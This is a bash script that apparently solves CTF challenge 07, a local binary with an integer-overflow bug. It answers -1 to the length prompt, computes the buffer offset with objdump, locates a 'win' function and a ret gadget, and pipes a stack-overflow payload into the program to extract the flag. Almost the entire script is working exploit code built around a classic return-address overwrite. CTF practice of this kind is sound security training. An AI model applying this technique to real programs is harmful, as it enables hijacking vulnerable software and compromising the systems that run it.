#!/usr/bin/env bash
# 07 Integer overflow from a Kali terminal: answer -1 to the length prompt, then send an overflow payload.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
cd ../public/07
off=$(( $(objdump -d -M intel ./chall | awk '/<vuln>:/,/^$/' | grep -B3 'call.*<read_n>' | grep -o 'rbp-0x[0-9a-f]*' | head -1 | cut -d- -f2) + 8 ))   # buffer passed to read_n
win=$(nm ./chall | awk '$3=="win"{print "0x"$1}')
ret=$(ROPgadget --binary ./chall --only ret | awk '/: ret$/ && !f {print $1; f=1}')
echo "[*] offset $off, win $win"
{ echo -1; python3 -c "import sys,struct; sys.stdout.buffer.write(b'A'*$off + struct.pack('<QQ', $ret, $win))"; } | ./chall | tee /tmp/o07 | tail -2
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/o07 | head -1)"
